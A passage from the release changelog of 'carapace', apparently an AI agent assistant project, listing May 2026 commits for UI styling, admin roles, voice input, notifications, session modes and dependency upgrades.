  ([`33d1680`](https://github.com/thiesgerken/carapace/commit/33d16808c73b4e64c701cc1ae5ad74587627c07a))

- 💄 style: show admin user badge
  ([`16acbd8`](https://github.com/thiesgerken/carapace/commit/16acbd85f16896219c3788c49788ba42500693ba))

- 💄 style: separate account name from avatar
  ([`aa85168`](https://github.com/thiesgerken/carapace/commit/aa8516866329d39ba7f80b0aa8a9f9754c7c4f15))

- 💄 style: show account name in header
  ([`d14f016`](https://github.com/thiesgerken/carapace/commit/d14f0164a257dd97147cca350fefb48be414e7c8))

- 💄 style: simplify account menu header
  ([`924db2a`](https://github.com/thiesgerken/carapace/commit/924db2ac4baab2012f9660d530b23b100694be87))

- 💄 style: narrow home navigation target
  ([`e6eb50f`](https://github.com/thiesgerken/carapace/commit/e6eb50fb660925f4c57f83e3f3eecfcb47c51697))

- 💄 style: polish account menu
  ([`356b9ac`](https://github.com/thiesgerken/carapace/commit/356b9ac61ced96712e949cc9e072e4a8f8fa4334))

- 💄 style: make brand navigate home
  ([`39217a6`](https://github.com/thiesgerken/carapace/commit/39217a66f5c361b97ef365cb48cb460a2e68fd13))

- 💄 style: add account menu avatar
  ([`8e96466`](https://github.com/thiesgerken/carapace/commit/8e96466f5d49710eea09df58d3012cda2cf98a7f))

- 💄 style: simplify users settings tab
  ([`857267d`](https://github.com/thiesgerken/carapace/commit/857267dee326814d4de21374f5f2e1455be7e9c5))

- 💄 style: mark current admin user
  ([`abbf424`](https://github.com/thiesgerken/carapace/commit/abbf42476eee45103621b8e800963589be2885ff))

- 💄 style: simplify admin settings labels
  ([`b71240b`](https://github.com/thiesgerken/carapace/commit/b71240b9a802604d33e7ffb156b5be05b8bb2723))

### Other


- 📝 docs: update admin user management docs
  ([`74f74e3`](https://github.com/thiesgerken/carapace/commit/74f74e3d428025ef409ad9f850cc54d8678f8c2f))

- 🔐 security: gate admin UI by user role
  ([`95a5284`](https://github.com/thiesgerken/carapace/commit/95a5284a72ebc4843ca006b033c35ac852b169c7))

- 🔐 security: require stronger admin token
  ([`b2e8e52`](https://github.com/thiesgerken/carapace/commit/b2e8e5261725e663fb3e052b2af035c31498230d))

### 🗑️ Deprecations


- 🗑️ remove standalone admin portal
  ([`8984a4d`](https://github.com/thiesgerken/carapace/commit/8984a4dc19b0e4239ed800ddef503dd62dc8a86d))

### ♻️ Refactoring


- ♻️ refactor: remove get_token auth shim
  ([`0999785`](https://github.com/thiesgerken/carapace/commit/099978544737103067b6c90fc99c9f6746e987ef))

## v0.123.3 (2026-05-24)


### ♻️ Refactoring


- ♻️ Merge pull request #171 from thiesgerken/feature/split-long-files
  ([`24bf823`](https://github.com/thiesgerken/carapace/commit/24bf823693111c987ee890f9a21bff5004fb951d))

- ♻️ refactor: backend file structure
  ([`24bf823`](https://github.com/thiesgerken/carapace/commit/24bf823693111c987ee890f9a21bff5004fb951d))

- ♻️ refactor: split engine.py into multiple files
  ([`d924c04`](https://github.com/thiesgerken/carapace/commit/d924c042e4cbdc2c944e343e6a6120e27a8d84c1))

### Other


- refactor
  ([`1ed7d6d`](https://github.com/thiesgerken/carapace/commit/1ed7d6d5d0393b67a94a8979d3e98086d025fecd))

- refactor init into history and sessions
  ([`f0be756`](https://github.com/thiesgerken/carapace/commit/f0be756d710b69357875a7b0b1bf453dd2c631b1))

- remove more legacy stuff
  ([`9b20ab4`](https://github.com/thiesgerken/carapace/commit/9b20ab4718664f7657adba6d3597925fba1afdbe))

- remove stale memory stuff and update docs
  ([`16ca62d`](https://github.com/thiesgerken/carapace/commit/16ca62d2ff785b3d6f95bf5ab421fabdfbe77a76))

- split server.py
  ([`490dcf1`](https://github.com/thiesgerken/carapace/commit/490dcf1ee81e7c795c9439f2839dd98e8f9f8266))

- use relative imports
  ([`c4aadc2`](https://github.com/thiesgerken/carapace/commit/c4aadc2c421561705f0f10c004cac5b9e1212046))

- further model refactor
  ([`8fd33b3`](https://github.com/thiesgerken/carapace/commit/8fd33b34f94fa28f90d08d7e66f158586ee977e7))

- refactor models.py into submodule
  ([`b56db99`](https://github.com/thiesgerken/carapace/commit/b56db9927a995e2fcf8ff10f08e039935b588bbd))

- approvals + usage/budget
  ([`86be3d6`](https://github.com/thiesgerken/carapace/commit/86be3d6e02b4a83a4fb5e55c22d753cedf92b9a5))

## v0.123.2 (2026-05-23)


### 🐛 Bug Fixes


- 🐛Merge pull request #168 from thiesgerken/bugfix/unknown-slash-user-message
  ([`cdb2090`](https://github.com/thiesgerken/carapace/commit/cdb2090d352103a0b2907accb24809f58ce67cc8))

- 🐛 fix: unknown slash text routing
  ([`cdb2090`](https://github.com/thiesgerken/carapace/commit/cdb2090d352103a0b2907accb24809f58ce67cc8))

- 🐛 fix: treat unknown slash text as user messages
  ([`cd0f8a6`](https://github.com/thiesgerken/carapace/commit/cd0f8a69359d030053e7e4d3a9a033f5f8212720))

## v0.123.1 (2026-05-23)


### Other


- Merge pull request #167 from thiesgerken/renovate/all-routine-dependencies
  ([`2968359`](https://github.com/thiesgerken/carapace/commit/296835948618fcbce97db41d86b1dcc9bbca2ca0))

- reorganize roadmap sections and enhance clarity on planned features
  ([`048d2ee`](https://github.com/thiesgerken/carapace/commit/048d2eefc4b9824fa943a5b4225c1fee47ff4c7e))

### ⬆️ Dependencies


- ⬆️ chore: upgrade nginx:alpine Docker digest to 7e8ff0a
  ([`2968359`](https://github.com/thiesgerken/carapace/commit/296835948618fcbce97db41d86b1dcc9bbca2ca0))

- ⬆️ chore: upgrade nginx:alpine Docker digest to 7e8ff0a
  ([`76423b8`](https://github.com/thiesgerken/carapace/commit/76423b8392ae9d66d70a00ef8f1abe4dc79683ec))

## v0.123.0 (2026-05-22)


### ✨ Features


- ✨Merge pull request #166 from thiesgerken/feature/voice-input
  ([`329c439`](https://github.com/thiesgerken/carapace/commit/329c439f0d08ea5f58aa0d84aa293cc630929ce4))

- ✨ feat: add voice input functionality to chat component
  ([`329c439`](https://github.com/thiesgerken/carapace/commit/329c439f0d08ea5f58aa0d84aa293cc630929ce4))

- ✨ feat: add voice input functionality to chat component
  ([`9b5a49c`](https://github.com/thiesgerken/carapace/commit/9b5a49ccef8de61932a07f3b020e9d10d9b840b8))

### 🐛 Bug Fixes


- 🐛 fix: prevent race condition on voice toggle
  ([`e52778f`](https://github.com/thiesgerken/carapace/commit/e52778fac2b779de1f787da79efc14160929dba6))

- 🐛 fix: resolve hydration mismatch on voice input check
  ([`3ca94cc`](https://github.com/thiesgerken/carapace/commit/3ca94ccb5164d4207b7508f46db8c329c236bd85))

### Other


- Merge branch 'main' into feature/voice-input
  ([`34f45a4`](https://github.com/thiesgerken/carapace/commit/34f45a40517f712f8acd7718b33aad20f7a56ac5))

- Merge pull request #164 from thiesgerken/renovate/all-routine-dependencies
  ([`324d40a`](https://github.com/thiesgerken/carapace/commit/324d40aace63c825b02d66c53b69a767852e32eb))

### ⬆️ Dependencies


- ⬆️ chore: upgrade all routine dependency updates
  ([`324d40a`](https://github.com/thiesgerken/carapace/commit/324d40aace63c825b02d66c53b69a767852e32eb))

- ⬆️ chore: upgrade all routine dependency updates
  ([`1995fb0`](https://github.com/thiesgerken/carapace/commit/1995fb004f5b7e5d19cfee773b1029e94177308d))

## v0.122.0 (2026-05-22)


### ✨ Features


- ✨Merge pull request #165 from thiesgerken/feat/live-unattended-attended-toggle
  ([`76646c3`](https://github.com/thiesgerken/carapace/commit/76646c379ca98d604fa03f0f4091fbd6ca89c39b))

- ✨ feat: implement in-place unattended-attended toggles
  ([`76646c3`](https://github.com/thiesgerken/carapace/commit/76646c379ca98d604fa03f0f4091fbd6ca89c39b))

- ✨ feat: implement in-place unattended-attended toggles
  ([`0d91c32`](https://github.com/thiesgerken/carapace/commit/0d91c324a62f6047c42ed7c8cad5dc337820f90a))

### ♻️ Refactoring


- ♻️ refactor: apply bugbot autofixes for session history concurrency & safety
  ([`81dc80c`](https://github.com/thiesgerken/carapace/commit/81dc80cb88d847e182f2014a004ff51260d7645e))

## v0.121.0 (2026-05-21)


### ✨ Features


- ✨ feat: mount /tmp in pvc as well
  ([`9b49452`](https://github.com/thiesgerken/carapace/commit/9b49452c4ccb38d12e88db5628b9f5b96a5c3b2c))

## v0.120.5 (2026-05-21)


### 🐛 Bug Fixes


- 🐛 fix: increase timeouts for sentinel
  ([`140100f`](https://github.com/thiesgerken/carapace/commit/140100f2e39e3752c204c189c3c2823cd4dd97d9))

### Other


- 📋 docs: forgot a screenshot
  ([`6176b17`](https://github.com/thiesgerken/carapace/commit/6176b179f8fc84be0c6331098575a6dc0cf3eba1))

- typo
  ([`48977d5`](https://github.com/thiesgerken/carapace/commit/48977d58f5af293367cb6b11b15672dd3a64deef))

- 📋 docs: more readme changes
  ([`7d8f69c`](https://github.com/thiesgerken/carapace/commit/7d8f69c3fc1cb9ce5143f4889ebed89c4dc24bc7))

## v0.120.4 (2026-05-18)


### Other


- Merge pull request #163 from thiesgerken/renovate/all-routine-dependencies
  ([`5e33854`](https://github.com/thiesgerken/carapace/commit/5e33854940c160e23cbb10be2a056f28724bb9b9))

- 📋Merge pull request #162 from thiesgerken/docs/new-screens
  ([`6779e7f`](https://github.com/thiesgerken/carapace/commit/6779e7fe0fb85722d415ad93f31840f8886047a5))

  📋 docs: new screenshots, use cute turtle logo

- spacing
  ([`61c6bf3`](https://github.com/thiesgerken/carapace/commit/61c6bf30d4b30f0268b9f2fcf3f3f97b6c5dbcce))

- 📋 docs: new screenshots, use cute turtle logo
  ([`23b605f`](https://github.com/thiesgerken/carapace/commit/23b605f5d34f4499b236e341ea7dde43198ea5dc))

### ⬆️ Dependencies


- ⬆️ chore: upgrade all routine dependency updates
  ([`5e33854`](https://github.com/thiesgerken/carapace/commit/5e33854940c160e23cbb10be2a056f28724bb9b9))

- ⬆️ chore: upgrade all routine dependency updates
  ([`0b6d8b7`](https://github.com/thiesgerken/carapace/commit/0b6d8b7a5dd1338803cded4d0aaeeec5279b12bd))

## v0.120.3 (2026-05-18)


### Other


- Merge pull request #161 from thiesgerken/renovate/lock-file-maintenance
  ([`1c95662`](https://github.com/thiesgerken/carapace/commit/1c9566235936b6eb8cf852d81a0d5bf6e1464e8b))

- docs: add note about matrix and CLI connectors in README
  ([`19fd98e`](https://github.com/thiesgerken/carapace/commit/19fd98efd39e3bcf936e75643a5974b969290859))

- 📋 docs: update project notes to motivation section with personal assistant rationale
  ([`44f9ae3`](https://github.com/thiesgerken/carapace/commit/44f9ae3bd10594b6ad5d3a6ba29cf4e40d6abf86))

- 📋 docs: update stale docs
  ([`036dc1d`](https://github.com/thiesgerken/carapace/commit/036dc1de9936a399276cbeed8183f70175576517))

### ⬆️ Dependencies


- ⬆️ chore: Lock file maintenance
  ([`1c95662`](https://github.com/thiesgerken/carapace/commit/1c9566235936b6eb8cf852d81a0d5bf6e1464e8b))

- ⬆️ chore: Lock file maintenance
  ([`fee3dfa`](https://github.com/thiesgerken/carapace/commit/fee3dfab00e53732f9a49a9be2bc7b2414909ec6))

## v0.120.2 (2026-05-17)


### Other


- Merge pull request #160 from thiesgerken/renovate/all-routine-dependencies
  ([`a13b795`](https://github.com/thiesgerken/carapace/commit/a13b7950726f499575aa210d850dc2a471c16bdb))

### ⬆️ Dependencies


- ⬆️ chore: upgrade all routine dependency updates
  ([`a13b795`](https://github.com/thiesgerken/carapace/commit/a13b7950726f499575aa210d850dc2a471c16bdb))

- ⬆️ chore: upgrade all routine dependency updates
  ([`fd4ff0a`](https://github.com/thiesgerken/carapace/commit/fd4ff0a1a82895b8bd6dd9070e7dd2ecdd8acb87))

## v0.120.1 (2026-05-17)


### Other


- 💚 ci: only use pyrefly, remove pyright config
  ([`ec3153f`](https://github.com/thiesgerken/carapace/commit/ec3153f919c7205e0e657a42af7d9af11ae72dce))

### 🐛 Bug Fixes


- 🐛 fix: deprecation warnings
  ([`f8ab31e`](https://github.com/thiesgerken/carapace/commit/f8ab31e2cefd28734f46fd5e3014dfee9032b97d))

## v0.120.0 (2026-05-17)


### 🐛 Bug Fixes


- 🐛 fix: tests
  ([`f6f6231`](https://github.com/thiesgerken/carapace/commit/f6f6231d391d3634691e4f61f234f6cc0f6554ac))

### ✨ Features


- ✨ feat: move shims from /root/.carapace to /workspace/.carapace for persistence
  ([`b98a1f0`](https://github.com/thiesgerken/carapace/commit/b98a1f0bd8f175e73f8258c889254a91a5351ae7))

## v0.119.5 (2026-05-15)


### 💄 UI/UX


- 💄 ui: fix ligatures for "--"
  ([`ab024fa`](https://github.com/thiesgerken/carapace/commit/ab024fa6ff9bcf4eb150202f674b4b03e7f5276d))

## v0.119.4 (2026-05-15)


### 🐛 Bug Fixes


- 🐛 fix: remove title=null
  ([`65398fc`](https://github.com/thiesgerken/carapace/commit/65398fca7709b7c6a8e872206ba1fbfec9720a98))

## v0.119.3 (2026-05-15)


### 🐛 Bug Fixes


- 🐛 fix: tell the agent that it's in readonly mode
  ([`d03be44`](https://github.com/thiesgerken/carapace/commit/d03be4434af5b03aa87abcde0d901a2610ea7561))

## v0.119.2 (2026-05-15)


### ⬆️ Dependencies


- ⬆️ chore: uv sync -U
  ([`7e593ad`](https://github.com/thiesgerken/carapace/commit/7e593ad61776b13ba281a1d3939c872dcf1c299a))

## v0.119.1 (2026-05-15)


### 🐛 Bug Fixes


- 🐛 fix: ValidationError during conflicting options during fork()
  ([`240190f`](https://github.com/thiesgerken/carapace/commit/240190f8f91e4ae9a7809d456b270935532a29ed))

## v0.119.0 (2026-05-15)


### ✨ Features


- ✨Merge pull request #158 from thiesgerken/feature/yolo_readonly
  ([`0378de0`](https://github.com/thiesgerken/carapace/commit/0378de0e3356c0a68373711054702ed54fe01917))

- ✨ feat: yolo and read-only modes for sessions
  ([`0378de0`](https://github.com/thiesgerken/carapace/commit/0378de0e3356c0a68373711054702ed54fe01917))

- ✨ feat: yolo and read-only modes for sessions
  ([`5f2dbc5`](https://github.com/thiesgerken/carapace/commit/5f2dbc557dd24928c11f82078fa9504fb03a9ee7))

### Other


- fix review comments
  ([`2d6955e`](https://github.com/thiesgerken/carapace/commit/2d6955e1bc7201922720ef7f229d5c5407e0f663))

- more aggressive grouping for renovate
  ([`2f8075e`](https://github.com/thiesgerken/carapace/commit/2f8075e93528fb8c9aef6135b5cb6e5087046925))

- fix test warnings
  ([`ce7023f`](https://github.com/thiesgerken/carapace/commit/ce7023f0bb20fb9827e3bb70cec69ae14387ef78))

- fix tests
  ([`8caa775`](https://github.com/thiesgerken/carapace/commit/8caa775772c19f00baa10b6753f528c0fd8ea6be))

- fix linter issues
  ([`fb07e7e`](https://github.com/thiesgerken/carapace/commit/fb07e7e8037dba0fd04d1abc72bab4b1cc6f21e8))

- remove default_private flag
  ([`d454078`](https://github.com/thiesgerken/carapace/commit/d454078af2d76d0a4ec8a28724717d7b31db5d41))

- improve persistent session handling in JobsView component
  ([`802cc21`](https://github.com/thiesgerken/carapace/commit/802cc212afa294bdfba59fb53fc9db75f880501c))

- augment jobs with new flags, refactor
  ([`1524d78`](https://github.com/thiesgerken/carapace/commit/1524d78ba4123a41c341ddca3f9257905f0c3b79))

### 💄 UI/UX


- 💄 styling for preferences
  ([`8fb4216`](https://github.com/thiesgerken/carapace/commit/8fb42166db220eef9fa6c96ee800561cf1e1eadc))

- 💄 ui: add theme picker
  ([`224f3d6`](https://github.com/thiesgerken/carapace/commit/224f3d68bb3d08d36f8fa709e1bc7b6a1bfdf1df))

- 💄 i18n: simplify model labels in English and German translations
  ([`31e88ec`](https://github.com/thiesgerken/carapace/commit/31e88eca5321a4205bec2e1e1a2089ba4d8b6051))

## v0.118.13 (2026-05-15)


### Other


- Merge pull request #154 from thiesgerken/renovate/ghcr.io-astral-sh-uv-python3.14-trixie-slim
  ([`d11dfea`](https://github.com/thiesgerken/carapace/commit/d11dfeaa7f4e962ef0584dd1ce95868f2b2daccd))

- Merge pull request #156 from thiesgerken/renovate/nginx-alpine
  ([`35ea6c8`](https://github.com/thiesgerken/carapace/commit/35ea6c8539ead4de2e8e1ae63a60e65384c22636))

- Merge pull request #153 from thiesgerken/renovate/ghcr.io-astral-sh-uv
  ([`876246f`](https://github.com/thiesgerken/carapace/commit/876246f3fd3c0a39e5d111a7aa9cde7fa1ae1723))

- Merge pull request #159 from thiesgerken/renovate/j178-prek-action-digest
  ([`b68b731`](https://github.com/thiesgerken/carapace/commit/b68b7319b76411fa94c6c2908de22a3f79676150))

- Merge pull request #152 from thiesgerken/renovate/pnpm-action-setup-digest
  ([`62fe9cc`](https://github.com/thiesgerken/carapace/commit/62fe9cc58508c9b42c73b0f4f243525601026eef))

- Merge pull request #151 from thiesgerken/renovate/all-minor-patch
  ([`90005af`](https://github.com/thiesgerken/carapace/commit/90005afd421d2ab63cf557a978a310164867eace))

### ⬆️ Dependencies


- ⬆️ chore: upgrade ghcr.io/astral-sh/uv:python3.14-trixie-slim Docker digest to 8090f78
  ([`d11dfea`](https://github.com/thiesgerken/carapace/commit/d11dfeaa7f4e962ef0584dd1ce95868f2b2daccd))

- ⬆️ chore: upgrade ghcr.io/astral-sh/uv:python3.14-trixie-slim Docker digest to 8090f78
  ([`4a22bb8`](https://github.com/thiesgerken/carapace/commit/4a22bb87c6f87ce119e55f527488f9672c31b1f7))

- ⬆️ chore: upgrade nginx:alpine Docker digest to feb6f75
  ([`35ea6c8`](https://github.com/thiesgerken/carapace/commit/35ea6c8539ead4de2e8e1ae63a60e65384c22636))

- ⬆️ chore: upgrade nginx:alpine Docker digest to feb6f75
  ([`cafb5d8`](https://github.com/thiesgerken/carapace/commit/cafb5d8dcf6306abdaa1b115322e0301fb0fa3c1))

- ⬆️ chore: upgrade ghcr.io/astral-sh/uv Docker digest to 1025398
  ([`876246f`](https://github.com/thiesgerken/carapace/commit/876246f3fd3c0a39e5d111a7aa9cde7fa1ae1723))

- ⬆️ chore: upgrade ghcr.io/astral-sh/uv Docker digest to 1025398
  ([`526cfa5`](https://github.com/thiesgerken/carapace/commit/526cfa55197807a9593c61b9f1ea38636e427449))

- ⬆️ chore: upgrade j178/prek-action digest to bdca6f1
  ([`b68b731`](https://github.com/thiesgerken/carapace/commit/b68b7319b76411fa94c6c2908de22a3f79676150))

- ⬆️ chore: upgrade j178/prek-action digest to bdca6f1
  ([`cadb0f6`](https://github.com/thiesgerken/carapace/commit/cadb0f6af626e1c7249d551843453335e1d713af))

- ⬆️ chore: upgrade pnpm/action-setup digest to 0e279bb
  ([`62fe9cc`](https://github.com/thiesgerken/carapace/commit/62fe9cc58508c9b42c73b0f4f243525601026eef))

- ⬆️ chore: upgrade pnpm/action-setup digest to 0e279bb
  ([`0b90802`](https://github.com/thiesgerken/carapace/commit/0b9080228a905e262c5263c7c88624f14b83ed01))

- ⬆️ chore: upgrade pnpm to 11.1.0
  ([`90005af`](https://github.com/thiesgerken/carapace/commit/90005afd421d2ab63cf557a978a310164867eace))

- ⬆️ chore: upgrade pnpm to 11.1.0
  ([`c3f51eb`](https://github.com/thiesgerken/carapace/commit/c3f51ebb18d1032a4904810710913542e36f79a6))

## v0.118.12 (2026-05-14)


### 💄 UI/UX


- 💄 ui: remove user bubble colors and update message component styling
  ([`ff13f99`](https://github.com/thiesgerken/carapace/commit/ff13f99dc737df3e40a40f6ceabf505af5ce80d4))

## v0.118.11 (2026-05-14)


### 💄 UI/UX


- 💄 ui: adjust user bubble colors in globals.css
  ([`5938c72`](https://github.com/thiesgerken/carapace/commit/5938c7275defc3e85d1e7a4a3c42d8f4db68aa2f))

- 💄 ui: update German translation for 'thinking' status
  ([`ca9bddf`](https://github.com/thiesgerken/carapace/commit/ca9bddfae218ef7876360659b30a983490851d01))

### Other


- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`af2b714`](https://github.com/thiesgerken/carapace/commit/af2b7143b37eefff518617ae7a1bb087bc175360))

## v0.118.10 (2026-05-14)


### 💄 UI/UX


- 💄 ui: update German translation for 'thinking' status
  ([`fff79d7`](https://github.com/thiesgerken/carapace/commit/fff79d7954291695a0c06759bfed1c2dc70d4324))

- 💄 ui: even more tweaking
  ([`16d7185`](https://github.com/thiesgerken/carapace/commit/16d7185b5781b42f4109153efb12f7b3b17a0b9d))

## v0.118.9 (2026-05-14)


### 🐛 Bug Fixes


- 🐛 fix(ui): pinning+grouping
  ([`41a31a8`](https://github.com/thiesgerken/carapace/commit/41a31a8da148d5d916284d3a087323d7b7ef12b3))

## v0.118.8 (2026-05-14)


### 💄 UI/UX


- 💄 ui: add archived chat visibility preference and related functionality
  ([`c2f986d`](https://github.com/thiesgerken/carapace/commit/c2f986de91b46cc81effcd746677f996536a58b1))

- 💄 ui: add model linking functionality in ChatView component
  ([`eac4e6e`](https://github.com/thiesgerken/carapace/commit/eac4e6e5a1f6cbc77cdbb6e57b6966b583e751eb))

- 💄 ui: adjust font styles and sizes in ThinkingBadge and ToolCallBadge components
  ([`2d54fd9`](https://github.com/thiesgerken/carapace/commit/2d54fd9434daf001ec2c49a8a92799d50072f7d0))

## v0.118.7 (2026-05-14)


### 💄 UI/UX


- 💄 ui: enhance session grouping by adding date sections and improving sidebar rendering
  ([`6d47437`](https://github.com/thiesgerken/carapace/commit/6d4743713e1f1e90e6a54f53c812c2e5086013e5))

## v0.118.6 (2026-05-14)


### 💄 UI/UX


- 💄 ui: disable hover buttons on mobile
  ([`4a3f262`](https://github.com/thiesgerken/carapace/commit/4a3f262b65ab66ad99876663f2f6101828cfb9bc))

## v0.118.5 (2026-05-14)


### 💄 UI/UX


- 💄 ui: allow user msgs full width as well
  ([`c37bc27`](https://github.com/thiesgerken/carapace/commit/c37bc271eb7c860c87124e916ff60a018b2394e6))

## v0.118.4 (2026-05-14)


### Other


- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`6cd6db7`](https://github.com/thiesgerken/carapace/commit/6cd6db773674a3bb376890b625535a4f2c50bff7))

## v0.118.3 (2026-05-14)


### 💄 UI/UX


- 💄 ui: small tweaks
  ([`4e72a24`](https://github.com/thiesgerken/carapace/commit/4e72a241acc611ea9ed4873984a5fb38da9a919a))

### 🐛 Bug Fixes


- 🐛 fix: aliases in k8s
  ([`7f41922`](https://github.com/thiesgerken/carapace/commit/7f4192253054895ed5cba5838ae71d2171b4de84))

### Other


- idea for ask mode
  ([`3395903`](https://github.com/thiesgerken/carapace/commit/33959031decbf552c4d0603776d1ef6ffb934e99))

- 🌐 fix(i18n): german thinking
  ([`53a8729`](https://github.com/thiesgerken/carapace/commit/53a8729bfa47aaae7fb737ded24dcd5abe1d0abc))

## v0.118.2 (2026-05-14)


### 💄 UI/UX


- 💄 style: refine chat detail typography
  ([`e31b011`](https://github.com/thiesgerken/carapace/commit/e31b0110c1dc39ae04dac64a3ae8aeffa59a3f02))

## v0.118.1 (2026-05-14)


### Other


- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`f0b2255`](https://github.com/thiesgerken/carapace/commit/f0b22551518c95dfa6ea4a7e69af41f7d3582704))

## v0.118.0 (2026-05-14)


### 🐛 Bug Fixes


- 🐛 remove weather mention from web skill
  ([`7bde63a`](https://github.com/thiesgerken/carapace/commit/7bde63ac7ee5564eede00e0daae89776b0027c36))

### ✨ Features


- ✨ feat: inject artificial tool responses upon interrupt
  ([`d684e03`](https://github.com/thiesgerken/carapace/commit/d684e03460e9e634651db0c41c107deaeda2dbe5))

## v0.117.9 (2026-05-14)


### 💄 UI/UX


- 💄 ui: tune font size and use serif font for text body
  ([`c49d729`](https://github.com/thiesgerken/carapace/commit/c49d72923620fb88322c011262362f483e50c067))

## v0.117.8 (2026-05-14)


### 🐛 Bug Fixes


- 🐛 fix: rerun skill setup after sandbox resume
  ([`5eda3a1`](https://github.com/thiesgerken/carapace/commit/5eda3a1b37ae073633374e323b664424a789c1fe))

## v0.117.7 (2026-05-14)


### 💄 UI/UX


- 💄 ui: two line tool calls
  ([`51340bb`](https://github.com/thiesgerken/carapace/commit/51340bb599af1abf5cb9f01e992fb9e9b5ae1387))

## v0.117.6 (2026-05-14)


### 🐛 Bug Fixes


- 🐛 fix: skip archive warning without sandbox state
  ([`ac00cbb`](https://github.com/thiesgerken/carapace/commit/ac00cbb44df5953bccddd6134b400afc879de021))

## v0.117.5 (2026-05-14)


### 🐛 Bug Fixes


- 🐛Merge pull request #157 from thiesgerken/feature/notifications
  ([`ffcd0f2`](https://github.com/thiesgerken/carapace/commit/ffcd0f227689dc55496ff7eb45a422a45d79e71d))

### ♻️ Refactoring


- ♻️ refactor: drop dead renotify path
  ([`ffcd0f2`](https://github.com/thiesgerken/carapace/commit/ffcd0f227689dc55496ff7eb45a422a45d79e71d))

- ♻️ refactor: drop dead renotify path
  ([`adb2f10`](https://github.com/thiesgerken/carapace/commit/adb2f102c440a9f2ff073b67cfeb9bb582faa28d))

### Other


- roadmap
  ([`82589db`](https://github.com/thiesgerken/carapace/commit/82589db39bb0d43a9b2639b00559bd740d05007c))

- Merge remote-tracking branch 'refs/remotes/origin/feature/notifications' into feature/notifications
  ([`75d5c64`](https://github.com/thiesgerken/carapace/commit/75d5c643b15928ee1e1ad29dbe10a25936b5f5be))

## v0.117.4 (2026-05-14)


### ✨ Features


- ✨Merge pull request #155 from thiesgerken/feature/notifications
  ([`64f4d69`](https://github.com/thiesgerken/carapace/commit/64f4d69894a1e1906514eaa1ecb042d3e3f57ca4))

- ✨ feat: notifications
  ([`64f4d69`](https://github.com/thiesgerken/carapace/commit/64f4d69894a1e1906514eaa1ecb042d3e3f57ca4))

### Other


- more linting
  ([`f326581`](https://github.com/thiesgerken/carapace/commit/f326581c1cbf778bede7d29bc17412a984e669ae))

- remove some logs again
  ([`d74558a`](https://github.com/thiesgerken/carapace/commit/d74558a46a03fc6286ca9f1320b8c3ca4d20a02e))

- renotify
  ([`402b726`](https://github.com/thiesgerken/carapace/commit/402b72605734e8f3a343ca80bd55142166cf4632))

- add debug logs
  ([`efa57aa`](https://github.com/thiesgerken/carapace/commit/efa57aa55dc1d884586b1a5534ff561d4ddd5cf3))

- cors
  ([`bfe6c8e`](https://github.com/thiesgerken/carapace/commit/bfe6c8edd16fcd635c3530a7afe85abe79118900))

- scrollable settings container
  ([`f88f4a3`](https://github.com/thiesgerken/carapace/commit/f88f4a38ffc94700c0defc9d27ea73d0063b3ef7))

- crc
  ([`21c9615`](https://github.com/thiesgerken/carapace/commit/21c9615cc75cfd5f79f90422dae68dcdfc348669))

- fix pem loading
  ([`059ffd8`](https://github.com/thiesgerken/carapace/commit/059ffd89e9637dd38aae4792a0748724fca421e5))

- typing
  ([`0da88a9`](https://github.com/thiesgerken/carapace/commit/0da88a987f20892556d6fa977ad9cc434b953f92))

- fix typing in channel.py
  ([`aa55fe4`](https://github.com/thiesgerken/carapace/commit/aa55fe4ea257f07480f9202c4c940ce304c5ad79))

- Merge remote-tracking branch 'refs/remotes/origin/feature/notifications' into feature/notifications
  ([`cdc6b99`](https://github.com/thiesgerken/carapace/commit/cdc6b99bc7a821ebe4ed0d62a2df1d9bbc7dd2f3))

- add pyrefly
  ([`877e378`](https://github.com/thiesgerken/carapace/commit/877e3786f24af0eca1f874b1fa8fe1d85234fffa))

- make the notifications testable
  ([`512ac86`](https://github.com/thiesgerken/carapace/commit/512ac86b144e27e461ad2ff31570c5b9c3075870))

- auto-generate vapid keys
  ([`efbde84`](https://github.com/thiesgerken/carapace/commit/efbde842e8f5840f4ada53e1d8853da75ec46fb3))

- add tests
  ([`b77dbcb`](https://github.com/thiesgerken/carapace/commit/b77dbcbf42e99a1a5f8460b0cfbb1fd2c279ac66))

- crc
  ([`c20c3bf`](https://github.com/thiesgerken/carapace/commit/c20c3bf0d00ba4f715cdf076bf0ed356d87c5e5e))

- crc
  ([`c191ecc`](https://github.com/thiesgerken/carapace/commit/c191ecc89dccb7a2320bb050e99196f5cbfd609d))

- fix lint
  ([`ea069bb`](https://github.com/thiesgerken/carapace/commit/ea069bb3ed582dc1c695ab1176bd0230940a7a91))

- crc
  ([`372a81e`](https://github.com/thiesgerken/carapace/commit/372a81eef9e167ac31016106ed461d821abfdb1a))

- fix: update esbuild configuration and enhance notification subscription component
  ([`8e7b99e`](https://github.com/thiesgerken/carapace/commit/8e7b99ed4eb885b9256e96759cbbca2051a9d08d))

- remove plans
  ([`96640c6`](https://github.com/thiesgerken/carapace/commit/96640c609a9be8e033b2948a61c3f59c516348b6))

- more tests
  ([`6cf0c2b`](https://github.com/thiesgerken/carapace/commit/6cf0c2bb82afd9f16d08bcd69a13a9ea70e66517))

- more tests
  ([`06abad4`](https://github.com/thiesgerken/carapace/commit/06abad485095ca62160b9f1a972a5d4a4fc01796))

- add tests
  ([`a9810c7`](https://github.com/thiesgerken/carapace/commit/a9810c7af710f5578c5ecc264c21d31006d71535))

- notifications in ui
  ([`e87b7a9`](https://github.com/thiesgerken/carapace/commit/e87b7a958757bce111607f2941b00b16d1b88a5e))

- docs
  ([`304d330`](https://github.com/thiesgerken/carapace/commit/304d3307b6c3f75901ac9a835528faddf2f396ef))

- documentation
  ([`b91b59f`](https://github.com/thiesgerken/carapace/commit/b91b59fc832728f72b9d14be29ba4163111955e1))

- implement push delivery
  ([`fc4ba4a`](https://github.com/thiesgerken/carapace/commit/fc4ba4ae8d4d249bd8644cd22a80de9eb13afef2))

- wire presence to ui
  ([`8f0ad37`](https://github.com/thiesgerken/carapace/commit/8f0ad3709c86f03653fac600c4777b15e8029c05))

- notifications backend
  ([`4f88c88`](https://github.com/thiesgerken/carapace/commit/4f88c887716543bfb9c3ae2e7c3d065627cfbe0b))

- notification planning
  ([`ae9d19c`](https://github.com/thiesgerken/carapace/commit/ae9d19c226ff8e643086258a773e0891bac06afc))

### 🐛 Bug Fixes


- 🐛 fix: address notification review feedback
